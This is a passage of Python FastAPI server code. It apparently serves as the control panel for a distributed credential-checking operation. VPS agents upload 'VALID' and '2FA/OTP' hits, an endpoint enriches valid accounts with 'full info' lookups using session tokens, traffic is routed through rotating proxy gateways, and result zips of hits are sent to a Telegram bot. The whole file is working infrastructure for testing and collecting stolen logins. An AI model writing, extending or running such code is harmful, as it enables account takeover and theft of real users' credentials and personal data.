        valid_rows = await db.export_hits(job_id, hit_type="VALID", dedup="per_job")
        otp_rows = await db.export_hits(job_id, hit_type="OTP", dedup="per_job")

        def _prep() -> tuple[str, bytes, dict]:
            out_dir = os.path.join(base_data, "jobs", job_id, "outputs")
            zpaths = (
                [os.path.join(out_dir, fn) for fn in sorted(os.listdir(out_dir)) if fn.endswith(".zip")]
                if os.path.isdir(out_dir)
                else []
            )
            cfg = job.get("config") or {}
            stem = re.sub(r"[^A-Za-z0-9._-]+", "_", str(cfg.get("filename") or "").strip()).strip("._-")
            zip_name = f"{stem}_{job_id}.zip" if stem else f"{job_id}.zip"
            summary = [
                f"Job ID   : {job_id}",
                f"Input    : {stem or '-'}",
                f"VPS      : {', '.join(cfg.get('vps_ids') or []) or '-'}",
            ]
            return _assemble_result_zip_sync(zip_name, summary, valid_rows, otp_rows, zpaths)

        return await asyncio.to_thread(_prep)

    async def _build_checked_vps_zip(vps_ids: list[str], scope: str = "latest") -> tuple[str, bytes, dict]:
        clean_ids = [_validate_safe_id(v, "vps_id") for v in vps_ids]
        if not clean_ids:
            raise HTTPException(status_code=400, detail="Check at least 1 VPS")
        nodes, _ = await db.list_nodes(offline_after_s=offline_s, stall_after_s=stall_s)
        by_id = {n["vps_id"]: n for n in nodes}
        unknown = [v for v in clean_ids if v not in by_id]
        if unknown:
            raise HTTPException(status_code=404, detail=f"Unknown VPS IDs: {', '.join(unknown)}")

        jobs = await db.list_jobs(limit=200)
        jobs_dir = os.path.join(base_data, "jobs")

        def _discover_pairs() -> tuple[set[tuple[str, str]], list[str]]:
            vid_set = set(clean_ids)
            pairs: set[tuple[str, str]] = set()
            if scope == "latest":
                for vid in clean_ids:
                    cur_jid = str((by_id[vid].get("telemetry") or {}).get("job_id") or "").strip()
                    if cur_jid:
                        pairs.add((cur_jid, vid))
                        continue
                    for j in jobs:
                        jid = j["job_id"]
                        zfp = os.path.join(jobs_dir, jid, "outputs", f"{vid}.zip")
                        if vid in (j.get("vps_ids") or []) or os.path.isfile(zfp):
                            pairs.add((jid, vid))
                            break
            else:
                for j in jobs:
                    jid = j["job_id"]
                    for vid in clean_ids:
                        zfp = os.path.join(jobs_dir, jid, "outputs", f"{vid}.zip")
                        if vid in (j.get("vps_ids") or []) or os.path.isfile(zfp):
                            pairs.add((jid, vid))
                for vid in clean_ids:
                    cur_jid = str((by_id[vid].get("telemetry") or {}).get("job_id") or "").strip()
                    if cur_jid:
                        pairs.add((cur_jid, vid))
                if os.path.isdir(jobs_dir):
                    for jid in os.listdir(jobs_dir):
                        od = os.path.join(jobs_dir, jid, "outputs")
                        if not os.path.isdir(od):
                            continue
                        for vid in vid_set:
                            if os.path.isfile(os.path.join(od, f"{vid}.zip")):
                                pairs.add((jid, vid))
            zpaths = sorted(
                os.path.join(jobs_dir, jid, "outputs", f"{vid}.zip")
                for jid, vid in pairs
                if os.path.isfile(os.path.join(jobs_dir, jid, "outputs", f"{vid}.zip"))
            )
            return pairs, zpaths

        target_pairs, zpaths = await asyncio.to_thread(_discover_pairs)
        target_jids = sorted({jid for jid, _ in target_pairs})
        valid_rows = [
            r for r in await db.export_hits_for_vps(clean_ids, "VALID", target_jids)
            if (r["job_id"], r["vps_id"]) in target_pairs
        ]
        otp_rows = [
            r for r in await db.export_hits_for_vps(clean_ids, "OTP", target_jids)
            if (r["job_id"], r["vps_id"]) in target_pairs
        ]
        label = "_".join(clean_ids[:3]) + (f"_+{len(clean_ids) - 3}" if len(clean_ids) > 3 else "")
        zip_name = f"output_{label}_{int(time.time())}.zip"
        summary = [
            f"VPS      : {', '.join(clean_ids)}",
            f"Scope    : {scope}",
            f"Jobs     : {', '.join(target_jids) or '-'}",
        ]
        return await asyncio.to_thread(_assemble_result_zip_sync, zip_name, summary, valid_rows, otp_rows, zpaths)

    async def _send_zip_to_telegram(zip_name: str, zbytes: bytes, counts: dict) -> dict:
        if not (resolved_tg_tok and resolved_tg_chat):
            raise HTTPException(status_code=400, detail="Telegram token/chat_id not configured")
        if len(zbytes) > 49 * 1024 * 1024:
            raise HTTPException(status_code=400, detail="output.zip > 49 MB (Telegram Bot API upload limit)")
        caption = (
            f"📦 Output {zip_name}\n"
            f"VALID: {counts['hit_valid.txt']} | 2FA: {counts['hit_2fa.txt']} | "
            f"INVALID: {counts['invalid.txt']} | ERR: {counts['err.txt']}"
        )
        try:
            res = await asyncio.to_thread(
                _send_telegram_zip_sync, resolved_tg_tok, resolved_tg_chat, zip_name, zbytes, caption
            )
        except (urllib.error.URLError, OSError) as exc:
            raise HTTPException(status_code=502, detail=f"Telegram send failed: {exc}") from exc
        if res.get("ok") is not True:
            raise HTTPException(status_code=502, detail=f"Telegram API failed: {res}")
        return {"ok": True, "zip_name": zip_name, "counts": counts}

    async def _dispatch_job_tg_zip(job_id: str) -> dict:
        zip_name, zbytes, counts = await _build_job_zip(job_id)
        out = await _send_zip_to_telegram(zip_name, zbytes, counts)

        def _mark_sent() -> None:
            jdir = os.path.join(base_data, "jobs", job_id)
            os.makedirs(jdir, exist_ok=True)
            with open(os.path.join(jdir, ".tg_sent"), "w", encoding="utf-8") as f:
                f.write(str(time.time()))

        await asyncio.to_thread(_mark_sent)
        return out

    async def _collect_merged_outputs(
        vps_ids: list[str] | None = None,
    ) -> tuple[list[str], list[str], dict[str, dict[str, list[str]]], dict[str, dict[str, list[str]]]]:
        nodes, _ = await db.list_nodes(offline_after_s=offline_s, stall_after_s=stall_s)
        known = {n["vps_id"] for n in nodes}
        if vps_ids:
            clean_ids = list(dict.fromkeys(_validate_safe_id(v, "vps_id") for v in vps_ids))
            unknown = [v for v in clean_ids if v not in known]
            if unknown:
                raise HTTPException(status_code=404, detail=f"Unknown VPS IDs: {', '.join(unknown)}")
        else:
            clean_ids = [n["vps_id"] for n in nodes]
        jobs = await db.list_jobs(limit=100)
        job_folder_map = {
            j["job_id"]: (j.get("filename") or j["job_id"])
            for j in jobs
        }

        valid_rows = await db.export_hits_for_vps(clean_ids, "VALID") if clean_ids else []
        otp_rows = await db.export_hits_for_vps(clean_ids, "OTP") if clean_ids else []

        vps_out_dir = os.path.join(base_data, "vps_outputs")
        arc_blobs: list[bytes] = []
        for vid in clean_ids:
            az = os.path.join(vps_out_dir, f"{vid}.zip")
            async with _get_job_lock(f"arc_{vid}"):
                raw_b = await asyncio.to_thread(lambda p=az: open(p, "rb").read() if os.path.isfile(p) else b"")
            if raw_b:
                arc_blobs.append(raw_b)

        def _canon_folder(raw_name: str) -> str:
            mapped = str(job_folder_map.get(raw_name) or raw_name)
            return re.sub(r"[^A-Za-z0-9._-]+", "_", mapped).strip("._-") or raw_name

        def _assemble_data() -> tuple[list[str], list[str], dict[str, dict[str, list[str]]], dict[str, dict[str, list[str]]]]:
            folder_lines: dict[str, dict[str, list[str]]] = {}
            folder_lines_seen: dict[str, dict[str, set[str]]] = {}
            folder_cards: dict[str, dict[str, list[str]]] = {}
            folder_cards_seen: dict[str, dict[str, set[str]]] = {}

            def _ingest(folder: str, rel: str, raw_text: str) -> None:
                if rel == ".done_valid.txt":
                    return
                fd = _canon_folder(folder)
                if rel == "full_info_upas_valid.txt" or rel.startswith("full_info_by_collector/"):
                    cards = _split_full_cards(raw_text)
                    if not cards:
                        return
                    blist = folder_cards.setdefault(fd, {}).setdefault(rel, [])
                    bseen = folder_cards_seen.setdefault(fd, {}).setdefault(rel, set())
                    for card in cards:
                        if card not in bseen:
                            bseen.add(card)
                            blist.append(card)
                else:
                    lines = [ln.strip() for ln in raw_text.splitlines() if ln.strip()]
                    if not lines:
                        return
                    llist = folder_lines.setdefault(fd, {}).setdefault(rel, [])
                    lseen = folder_lines_seen.setdefault(fd, {}).setdefault(rel, set())
                    for s in lines:
                        if s not in lseen:
                            lseen.add(s)
                            llist.append(s)

            for raw_b in arc_blobs:
                try:
                    parsed = _validate_and_read_output_zip(raw_b, entry_checker=_is_allowed_archive_entry)
                    for entry, raw_text in parsed.items():
                        folder, rel = entry.split("/", 1)
                        _ingest(folder, rel, raw_text)
                except Exception:
                    continue

            for rel, rows in (("hit_valid.txt", valid_rows), ("hit_2fa.txt", otp_rows)):
                for r in rows:
                    ln = str(r.get("raw_line") or "").strip()
                    if ln:
                        _ingest(str(r["job_id"]), rel, ln)

            jobs_dir = os.path.join(base_data, "jobs")
            target_set = set(clean_ids)
            if target_set and os.path.isdir(jobs_dir):
                for jid in sorted(os.listdir(jobs_dir)):
                    od = os.path.join(jobs_dir, jid, "outputs")
                    if not os.path.isdir(od):
                        continue
                    for fn in sorted(os.listdir(od)):
                        if not fn.endswith(".zip"):
                            continue
                        vid = fn[:-4]
                        if vid not in target_set:
                            continue
                        try:
                            with open(os.path.join(od, fn), "rb") as f:
                                parsed = _validate_and_read_output_zip(f.read(), entry_checker=_is_allowed_output_entry)
                            for rel, raw_text in parsed.items():
                                _ingest(jid, rel, raw_text)
                        except Exception:
                            continue

            folders = sorted(set(folder_lines.keys()) | set(folder_cards.keys()))
            return clean_ids, folders, folder_lines, folder_cards

        return await asyncio.to_thread(_assemble_data)

    def _folder_tier_counts(fc: dict[str, list[str]]) -> dict[str, int]:
        counts: dict[str, int] = {}
        for rel, cards in fc.items():
            if rel.startswith("full_info_by_collector/") and cards:
                tkey = rel.split("/", 1)[1]
                counts[tkey] = counts.get(tkey, 0) + len(cards)
        if not counts and fc.get("full_info_upas_valid.txt"):
            for card in fc["full_info_upas_valid.txt"]:
                tkey = _infer_tier_bucket(card)
                counts[tkey] = counts.get(tkey, 0) + 1
        return counts

    async def _build_single_output_zip(vps_ids: list[str] | None = None) -> tuple[str, bytes, dict]:
        clean_ids, folders, folder_lines, folder_cards = await _collect_merged_outputs(vps_ids)

        def _pack_zip() -> tuple[str, bytes, dict]:
            tot_v = sum(len((folder_lines.get(fd) or {}).get("hit_valid.txt") or []) for fd in folders)
            tot_f = sum(len((folder_cards.get(fd) or {}).get("full_info_upas_valid.txt") or []) for fd in folders)
            tot_o = sum(len((folder_lines.get(fd) or {}).get("hit_2fa.txt") or []) for fd in folders)
            tot_i = sum(len((folder_lines.get(fd) or {}).get("invalid.txt") or []) for fd in folders)
            tot_e = sum(len((folder_lines.get(fd) or {}).get("err.txt") or []) for fd in folders)

            valid_folders = [
                fd for fd in folders
                if ((folder_lines.get(fd) or {}).get("hit_valid.txt") or (folder_cards.get(fd) or {}))
            ]
            summary_rows = [
                f"VPS      : {', '.join(clean_ids) or '-'}",
                f"Folders  : {len(valid_folders)}",
                f"Valid    : {tot_v} (Full Info: {tot_f})",
                f"2FA/OTP  : {tot_o}",
                f"Invalid  : {tot_i}",
                f"Error    : {tot_e}",
                "",
            ]
            for fd in valid_folders:
                fl = folder_lines.get(fd) or {}
                fc = folder_cards.get(fd) or {}
                summary_rows.append(
                    f"- {fd}/ -> Valid:{len(fl.get('hit_valid.txt') or [])} "
                    f"Full:{len(fc.get('full_info_upas_valid.txt') or [])} "
                    f"2FA:{len(fl.get('hit_2fa.txt') or [])} "
                    f"Invalid:{len(fl.get('invalid.txt') or [])} Err:{len(fl.get('err.txt') or [])}"
                )

            buf = io.BytesIO()
            with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
                zf.writestr("summary.txt", ("\n".join(summary_rows) + "\n").encode("utf-8"))
                for fd in valid_folders:
                    vlines = (folder_lines.get(fd) or {}).get("hit_valid.txt") or []
                    if vlines:
                        zf.writestr(f"{fd}/hit_valid.txt", ("\n".join(vlines) + "\n").encode("utf-8"))
                    for rel, cards in sorted((folder_cards.get(fd) or {}).items()):
                        if cards:
                            body = f"\n\n{_CARD_SEP}\n\n".join(cards) + f"\n\n{_CARD_SEP}\n"
                            zf.writestr(f"{fd}/{rel}", body.encode("utf-8"))

            counts = {
                "hit_valid.txt": tot_v,
                "hit_2fa.txt": tot_o,
                "invalid.txt": tot_i,
                "err.txt": tot_e,
                "full_info": tot_f,
                "folders": len(valid_folders),
            }
            return "output.zip", buf.getvalue(), counts

        return await asyncio.to_thread(_pack_zip)

    @app.post("/api/v1/results/collectors", dependencies=[Depends(require_ui_auth)])
    async def collector_tier_counts(body: OutputZipBody):
        nodes, _ = await db.list_nodes(offline_after_s=offline_s, stall_after_s=stall_s)
        known = {n["vps_id"] for n in nodes}
        if body.vps_ids:
            clean_ids = list(dict.fromkeys(_validate_safe_id(v, "vps_id") for v in body.vps_ids))
            unknown = [v for v in clean_ids if v not in known]
            if unknown:
                raise HTTPException(status_code=404, detail=f"Unknown VPS IDs: {', '.join(unknown)}")
            target_set = set(clean_ids)
        else:
            clean_ids = [n["vps_id"] for n in nodes]
            target_set = set(clean_ids)

        running_pairs: list[tuple[str, str]] = []
        for n in nodes:
            vid = n["vps_id"]
            if vid not in target_set or n.get("effective_state") not in ("RUNNING", "ROTATING", "STARTING"):
                continue
            jid = str((n.get("telemetry") or {}).get("job_id") or "").strip()
            if jid and _VPS_ID_PAT.match(jid) and ".." not in jid:
                running_pairs.append((vid, jid))

        def _count_tiers() -> dict:
            tier_counts: dict[str, int] = {k: 0 for k, _ in _COLLECTOR_TIERS}
            seen_per_job: dict[tuple[str, str], set[str]] = {}
            jobs_dir = os.path.join(base_data, "jobs")
            for vid, jid in running_pairs:
                zp = os.path.join(jobs_dir, jid, "outputs", f"{vid}.zip")
                if not os.path.isfile(zp):
                    continue
                try:
                    with open(zp, "rb") as f:
                        parsed = _validate_and_read_output_zip(f.read(), entry_checker=_is_allowed_output_entry)
                except Exception:
                    continue
                fc: dict[str, list[str]] = {}
                for rel, raw_text in parsed.items():
                    if rel == "full_info_upas_valid.txt" or rel.startswith("full_info_by_collector/"):
                        cards = _split_full_cards(raw_text)
                        if not cards:
                            continue
                        seen = seen_per_job.setdefault((jid, rel), set())
                        uniq = [c for c in cards if c not in seen and not seen.add(c)]
                        if uniq:
                            fc[rel] = uniq
                for tkey, cnt in _folder_tier_counts(fc).items():
                    if tkey in tier_counts:
                        tier_counts[tkey] += cnt
            return {
                "vps_ids": clean_ids,
                "running_jobs": sorted({jid for _, jid in running_pairs}),
                "tiers": [{"key": k, "label": lbl, "count": tier_counts[k]} for k, lbl in _COLLECTOR_TIERS],
                "total_cards": sum(tier_counts.values()),
            }

        return await asyncio.to_thread(_count_tiers)

    @app.post("/api/v1/results/output.zip", dependencies=[Depends(require_ui_auth)])
    async def download_single_output_zip(body: OutputZipBody):
        zip_name, zbytes, _ = await _build_single_output_zip(body.vps_ids or None)
        return Response(
            zbytes,
            media_type="application/zip",
            headers={"Content-Disposition": f'attachment; filename="{zip_name}"'},
        )

    @app.post("/api/v1/results/output-zip/telegram", dependencies=[Depends(require_ui_auth)])
    async def send_single_output_zip_telegram(body: OutputZipBody):
        zip_name, zbytes, counts = await _build_single_output_zip(body.vps_ids or None)
        return await _send_zip_to_telegram(zip_name, zbytes, counts)

    @app.post("/api/v1/results/clear", dependencies=[Depends(require_ui_auth)])
    async def clear_client_and_server_outputs(body: ClearOutputsBody):
        clr_mode = (body.mode or "valid").strip().lower()
        if clr_mode not in ("valid", "all"):
            raise HTTPException(status_code=400, detail="mode must be 'valid' or 'all'")
        nodes, _ = await db.list_nodes(offline_after_s=offline_s, stall_after_s=stall_s)
        by_id = {n["vps_id"]: n for n in nodes}
        if body.vps_ids:
            clean_ids = list(dict.fromkeys(_validate_safe_id(v, "vps_id") for v in body.vps_ids))
            unknown = [v for v in clean_ids if v not in by_id]
            if unknown:
                raise HTTPException(status_code=404, detail=f"Unknown VPS IDs: {', '.join(unknown)}")
            scoped = True
        else:
            clean_ids = [n["vps_id"] for n in nodes]
            scoped = False

        stop_req = bool(body.stop_running) or clr_mode == "all"
        skipped_running: list[str] = []
        target_ids: list[str] = []
        for vid in clean_ids:
            eff_st = (by_id.get(vid) or {}).get("effective_state")
            if clr_mode == "valid" and not stop_req and eff_st in ("RUNNING", "ROTATING", "STARTING"):
                skipped_running.append(vid)
            else:
                target_ids.append(vid)
        clean_ids = target_ids
        if skipped_running:
            scoped = True

        queued = [
            await _push_command_to_node(vid, "CLEAR_OUTPUTS", {"stop_first": stop_req, "mode": clr_mode})
            for vid in clean_ids
        ]

        server_stats = {"vps_zips": 0, "job_dirs": 0, "hits": 0, "jobs": 0, "commands": 0, "mode": clr_mode}
        if body.clear_server and (clean_ids or not scoped):
            def _is_valid_entry(rel_name: str) -> bool:
                bn = rel_name.split("/", 1)[-1] if "/" in rel_name else rel_name
                return bn == "hit_valid.txt" or bn == "full_info_upas_valid.txt" or bn.startswith("full_info_by_collector/")

            def _strip_valid_from_zip(zp: str, archive_mode: bool) -> bool:
                try:
                    with open(zp, "rb") as f:
                        checker = _is_allowed_archive_entry if archive_mode else _is_allowed_output_entry
                        parsed = _validate_and_read_output_zip(f.read(), entry_checker=checker)
                except Exception:
                    return False
                kept: dict[str, str] = {}
                changed = False
                done_to_add: dict[str, set[str]] = {}
                for k, v in parsed.items():
                    if k.endswith("/hit_valid.txt") or k == "hit_valid.txt":
                        pfx = k.rsplit("/", 1)[0] + "/" if "/" in k else ""
                        keys = extract_done_keys_from_texts({"hit_valid.txt": v})
                        if keys:
                            done_to_add.setdefault(f"{pfx}.done_valid.txt", set()).update(keys)
                        changed = True
                    elif _is_valid_entry(k):
                        changed = True
                    else:
                        kept[k] = v
                if not changed:
                    return False
                for dk_path, new_keys in done_to_add.items():
                    cur_keys = extract_done_keys_from_texts({".done_valid.txt": kept.get(dk_path, "")})
                    merged_keys = sorted(cur_keys | new_keys)
                    if merged_keys:
                        kept[dk_path] = "\n".join(merged_keys) + "\n"
                tmp = f"{zp}.tmp"
                with zipfile.ZipFile(tmp, "w", compression=zipfile.ZIP_DEFLATED) as zf:
                    for rel, content in kept.items():
                        zf.writestr(rel, content.encode("utf-8"))
                os.replace(tmp, zp)
                return True

            async def _wipe_server_files() -> tuple[int, int]:
                vps_mod = 0
                job_mod = 0
                vdir = os.path.join(base_data, "vps_outputs")
                jroot = os.path.join(base_data, "jobs")
                if os.path.isdir(vdir):
                    for fn in sorted(os.listdir(vdir)):
                        if not fn.endswith(".zip"):
                            continue
                        vid_fn = fn[:-4]
                        if scoped and vid_fn not in clean_ids:
                            continue
                        zp = os.path.join(vdir, fn)
                        async with _get_job_lock(f"arc_{vid_fn}"):
                            if clr_mode == "all":
                                if await asyncio.to_thread(os.path.isfile, zp):
                                    with contextlib.suppress(OSError):
                                        await asyncio.to_thread(os.remove, zp)
                                        vps_mod += 1
                            elif await asyncio.to_thread(_strip_valid_from_zip, zp, True):
                                vps_mod += 1
                if os.path.isdir(jroot):
                    for jid in sorted(os.listdir(jroot)):
                        jp = os.path.join(jroot, jid)
                        async with _get_job_lock(jid):
                            if clr_mode == "all" and not scoped:
                                await asyncio.to_thread(shutil.rmtree, jp, True)
                                job_mod += 1
                                continue
                            od = os.path.join(jp, "outputs")
                            if not os.path.isdir(od):
                                continue
                            if clr_mode == "all":
                                for vid in clean_ids:
                                    for ext in (".zip", ".done"):
                                        zp = os.path.join(od, f"{vid}{ext}")
                                        if await asyncio.to_thread(os.path.isfile, zp):
                                            with contextlib.suppress(OSError):
                                                await asyncio.to_thread(os.remove, zp)
                                                job_mod += 1
                            else:
                                for fn in sorted(os.listdir(od)):
                                    if fn.endswith(".zip") and (not scoped or fn[:-4] in clean_ids):
                                        if await asyncio.to_thread(_strip_valid_from_zip, os.path.join(od, fn), False):
                                            job_mod += 1
                return vps_mod, job_mod

            vps_del, job_del = await _wipe_server_files()
            db_res = await db.clear_outputs_and_history(clean_ids if scoped else None, valid_only=(clr_mode == "valid"))
            server_stats = {"vps_zips": vps_del, "job_dirs": job_del, **db_res, "mode": clr_mode}

        await _broadcast_snapshot()
        return {"ok": True, "queued": queued, "server": server_stats, "scoped": scoped, "skipped_running": skipped_running}

    @app.post("/api/v1/results/checked/zip", dependencies=[Depends(require_ui_auth)])
    async def download_checked_results_zip(body: CheckedResultsBody):
        zip_name, zbytes, _ = await _build_checked_vps_zip(body.vps_ids, scope=body.scope)
        return Response(
            zbytes,
            media_type="application/zip",
            headers={"Content-Disposition": f'attachment; filename="{zip_name}"'},
        )

    @app.post("/api/v1/results/checked/telegram", dependencies=[Depends(require_ui_auth)])
    async def send_checked_results_telegram(body: CheckedResultsBody):
        zip_name, zbytes, counts = await _build_checked_vps_zip(body.vps_ids, scope=body.scope)
        return await _send_zip_to_telegram(zip_name, zbytes, counts)

    @app.get("/api/v1/results/{job_id}/zip", dependencies=[Depends(require_ui_auth)])
    async def download_results_zip(job_id: str):
        jid = _validate_safe_id(job_id, "job_id")
        async with _get_job_lock(jid):
            zip_name, zbytes, _ = await _build_job_zip(jid)
        return Response(
            zbytes,
            media_type="application/zip",
            headers={"Content-Disposition": f'attachment; filename="{zip_name}"'},
        )

    @app.post("/api/v1/results/{job_id}/telegram", dependencies=[Depends(require_ui_auth)])
    async def send_results_telegram(job_id: str):
        jid = _validate_safe_id(job_id, "job_id")
        async with _get_job_lock(jid):
            return await _dispatch_job_tg_zip(jid)

    @app.get("/api/v1/results/{job_id}", dependencies=[Depends(require_ui_auth)])
    async def get_results(
        job_id: str,
        hit_type: str = Query(default="VALID"),
        dedup: str = Query(default="per_job"),
        format: str = Query(default="json"),
    ):
        target_job = None if job_id == "all" else _validate_safe_id(job_id, "job_id")
        rows = await db.export_hits(target_job, hit_type=hit_type, dedup=dedup)
        if format == "txt":
            body = "\n".join(r["raw_line"] for r in rows) + ("\n" if rows else "")
            return PlainTextResponse(body, media_type="text/plain; charset=utf-8")
        return {"job_id": job_id, "hit_type": hit_type.upper(), "dedup": dedup, "count": len(rows), "hits": rows}

    @app.get("/api/v1/agent/pending-commands")
    async def pending_commands(vps_id: str = Depends(require_agent_auth)):
        cmds = await db.get_unacked_commands(vps_id)
        await db.mark_delivered([c["cmd_id"] for c in cmds])
        await db.touch_seen(vps_id)
        return {"commands": cmds}

    @app.post("/api/v1/agent/register-job")
    async def register_agent_job(body: RegisterJobBody, vps_id: str = Depends(require_agent_auth)):
        jid = _validate_safe_id(body.job_id, "job_id")
        if not jid.startswith("manual_"):
            raise HTTPException(status_code=403, detail="Only manual jobs can be registered by agents")
        existing = await db.get_job(jid)
        exp = (existing or {}).get("config", {}).get("vps_ids") or []
        if exp and vps_id not in exp:
            raise HTTPException(status_code=403, detail="Job already belongs to another VPS")
        stem = re.sub(r"[^A-Za-z0-9._-]+", "_", os.path.splitext(body.filename or "")[0]).strip("._-")[:40]
        await db.upsert_manual_job(jid, vps_id, stem)
        await db.touch_seen(vps_id)
        await hub.broadcast_ui({"type": "job_output_ready", "job_id": jid, "vps_id": vps_id, "tg_sent": False})
        return {"ok": True, "job_id": jid}

    @app.post("/api/v1/agent/hits")
    async def upload_hits(body: HitsBatchBody, vps_id: str = Depends(require_agent_auth)):
        jid = _validate_safe_id(body.job_id, "job_id")
        inserted, received = await db.insert_hits(jid, vps_id, body.hit_type, body.lines)
        await db.touch_seen(vps_id)
        if inserted > 0:
            await hub.broadcast_ui({"type": "hits_added", "job_id": jid, "vps_id": vps_id, "hit_type": body.hit_type, "inserted": inserted})
        return {"ok": True, "inserted": inserted, "received": received}

    @app.post("/api/v1/agent/lookup-valid")
    async def agent_lookup_valid(body: LookupValidBody, vps_id: str = Depends(require_agent_auth)):
        if any(c in body.session for c in ("\r", "\n", "\x00", "&")):
            raise HTTPException(status_code=422, detail="Invalid characters in session")
        safe_upas = body.upas.replace("\r", "").replace("\n", "").replace("\x00", "")
        await db.touch_seen(vps_id)
        with _lookup_init_lock:
            if _lookup_state.get("closing"):
                raise HTTPException(status_code=503, detail="Server shutting down")
            lexec = _lookup_state.get("exec")
            if not isinstance(lexec, ThreadPoolExecutor):
                lexec = ThreadPoolExecutor(max_workers=24, thread_name_prefix="induk_info")
                _lookup_state["exec"] = lexec
        loop = asyncio.get_running_loop()
        try:
            info_res = await asyncio.wait_for(
                loop.run_in_executor(lexec, _run_server_valid_lookup, body.guid, body.session, safe_upas),
                timeout=34.0,
            )
        except (ModuleNotFoundError, ImportError, RuntimeError) as exc:
            raise HTTPException(status_code=503, detail=f"Server lookup unavailable: {exc}") from exc
        except asyncio.TimeoutError:
            return {"ok": False, "error": "lookup_timeout", "info_res": None}
        return {"ok": True, "info_res": info_res}

    @app.post("/api/v1/agent/outputs-archive")
    async def upload_agent_outputs_archive(request: Request, vps_id: str = Depends(require_agent_auth)):
        chunks: list[bytes] = []
        total_rx = 0
        async for chunk in request.stream():
            total_rx += len(chunk)
            if total_rx > _MAX_ZIP_UPLOAD_BYTES:
                raise HTTPException(status_code=413, detail="Output archive too large")
            chunks.append(chunk)
        raw = b"".join(chunks)
        try:
            parsed = await asyncio.to_thread(_validate_and_read_output_zip, raw, _is_allowed_archive_entry)
        except ValueError as ve:
            raise HTTPException(status_code=400, detail=str(ve))
        except Exception as exc:
            raise HTTPException(status_code=400, detail="Invalid output archive zip") from exc

        def _save_archive() -> None:
            vdir = os.path.join(base_data, "vps_outputs")
            os.makedirs(vdir, exist_ok=True)
            dst = os.path.join(vdir, f"{vps_id}.zip")
            tmp = f"{dst}.tmp.{secrets.token_hex(4)}"
            with open(tmp, "wb") as f:
                f.write(raw)
            os.replace(tmp, dst)

        async with _get_job_lock(f"arc_{vps_id}"):
            await asyncio.to_thread(_save_archive)
        await db.touch_seen(vps_id)
        await hub.broadcast_ui({"type": "job_output_ready", "job_id": "output.zip", "vps_id": vps_id, "tg_sent": False})
        return {"ok": True, "vps_id": vps_id, "files": len(parsed)}

    @app.post("/api/v1/agent/output/{job_id}")
    async def upload_agent_output(
        job_id: str,
        request: Request,
        partial: int = Query(default=0),
        vps_id: str = Depends(require_agent_auth),
    ):
        jid = _validate_safe_id(job_id, "job_id")
        job = await db.get_job(jid)
        if jid.startswith("manual_") and (not job or not (job.get("config") or {}).get("vps_ids")):
            await db.upsert_manual_job(jid, vps_id, "")
            job = await db.get_job(jid)
        if not job:
            raise HTTPException(status_code=404, detail=f"Job not found: {jid}")
        expected = set((job.get("config") or {}).get("vps_ids") or [])
        if expected and vps_id not in expected:
            raise HTTPException(status_code=403, detail="VPS not assigned to this job")

        chunks: list[bytes] = []
        total_rx = 0
        async for chunk in request.stream():
            total_rx += len(chunk)
            if total_rx > _MAX_ZIP_UPLOAD_BYTES:
                raise HTTPException(status_code=413, detail="Output zip too large")
            chunks.append(chunk)
        raw = b"".join(chunks)

        try:
            await asyncio.to_thread(_validate_and_read_output_zip, raw)
        except ValueError as ve:
            raise HTTPException(status_code=400, detail=str(ve))
        except Exception as exc:
            raise HTTPException(status_code=400, detail="Invalid output zip") from exc

        async with _get_job_lock(jid):
            def _save_and_check() -> tuple[set[str], bool]:
                jdir = os.path.join(base_data, "jobs", jid)
                odir = os.path.join(jdir, "outputs")
                os.makedirs(odir, exist_ok=True)
                zdst = os.path.join(odir, f"{vps_id}.zip")
                ztmp = f"{zdst}.tmp.{secrets.token_hex(4)}"
                with open(ztmp, "wb") as f:
                    f.write(raw)
                os.replace(ztmp, zdst)
                if not partial:
                    with open(os.path.join(odir, f"{vps_id}.done"), "w", encoding="utf-8") as fd:
                        fd.write("1")
                done = {fn[:-5] for fn in os.listdir(odir) if fn.endswith(".done")}
                sent = os.path.isfile(os.path.join(jdir, ".tg_sent"))
                return done, sent

            done_vps, _ = await asyncio.to_thread(_save_and_check)
            await db.touch_seen(vps_id)
        if not partial and (not expected or expected.issubset(done_vps)):
            await db.set_job_status(jid, "DONE")

        if not partial:
            await hub.broadcast_ui({"type": "job_output_ready", "job_id": jid, "vps_id": vps_id, "tg_sent": False})
        return {"ok": True, "job_id": jid, "tg_auto_sent": False}

    def _resolve_gw_cfg(loopback: bool = True) -> tuple[str, str]:
        u = (os.environ.get("INDUK_GATEWAY_URL") or os.environ.get("UFASPROXY_URL") or "").strip()
        t = (os.environ.get("INDUK_GATEWAY_TOKEN") or os.environ.get("UFASPROXY_TOKEN") or "").strip()
        tok_env = os.path.join(resolved_repo, "token.env")
        if (not u or not t) and os.path.isfile(tok_env):
            with contextlib.suppress(OSError):
                with open(tok_env, encoding="utf-8", errors="ignore") as tfh:
                    for ln in tfh:
                        if "=" not in ln or ln.lstrip().startswith("#"):
                            continue
                        k, v = ln.split("=", 1)
                        k = k.strip()
                        v = v.strip().strip('"').strip("'")
                        if k == "UFASPROXY_URL" and not u:
                            u = v
                        elif k == "UFASPROXY_TOKEN" and not t:
                            t = v
        if loopback and u:
            import urllib.parse as _up
            pr = _up.urlsplit(u)
            if pr.port:
                u = f"http://127.0.0.1:{pr.port}"
        return u.rstrip("/"), t

    @app.get("/api/v1/vpn/gateway", dependencies=[Depends(require_ui_auth)])
    async def get_vpn_gateway_status():
        gw_url, gw_tok = _resolve_gw_cfg()
        if not gw_url or not gw_tok:
            return {"ok": False, "configured": False}

        def _fetch() -> dict:
            import json as _json
            req = urllib.request.Request(
                f"{gw_url}/status",
                headers={"Authorization": f"Bearer {gw_tok}"},
            )
            with urllib.request.urlopen(req, timeout=2.0) as r:
                return _json.loads(r.read().decode("utf-8", "replace"))

        try:
            data = await asyncio.to_thread(_fetch)
            data["configured"] = True
            return data
        except Exception as exc:
            return {"ok": False, "configured": True, "error": str(exc)[:120]}

    @app.post("/api/v1/vpn/gateway/release", dependencies=[Depends(require_ui_auth)])
    async def release_vpn_gateway_lease(body: GatewayReleaseBody):
        gw_url, gw_tok = _resolve_gw_cfg()
        if not gw_url or not gw_tok:
            raise HTTPException(status_code=400, detail="Gateway not configured")
        lid = (body.lease_id or "").strip()
        if not body.all and not lid:
            raise HTTPException(status_code=422, detail="lease_id or all=true is required")
        if lid and (not _VPS_ID_PAT.match(lid) or ".." in lid):
            raise HTTPException(status_code=422, detail=f"Invalid lease_id: {lid!r}")

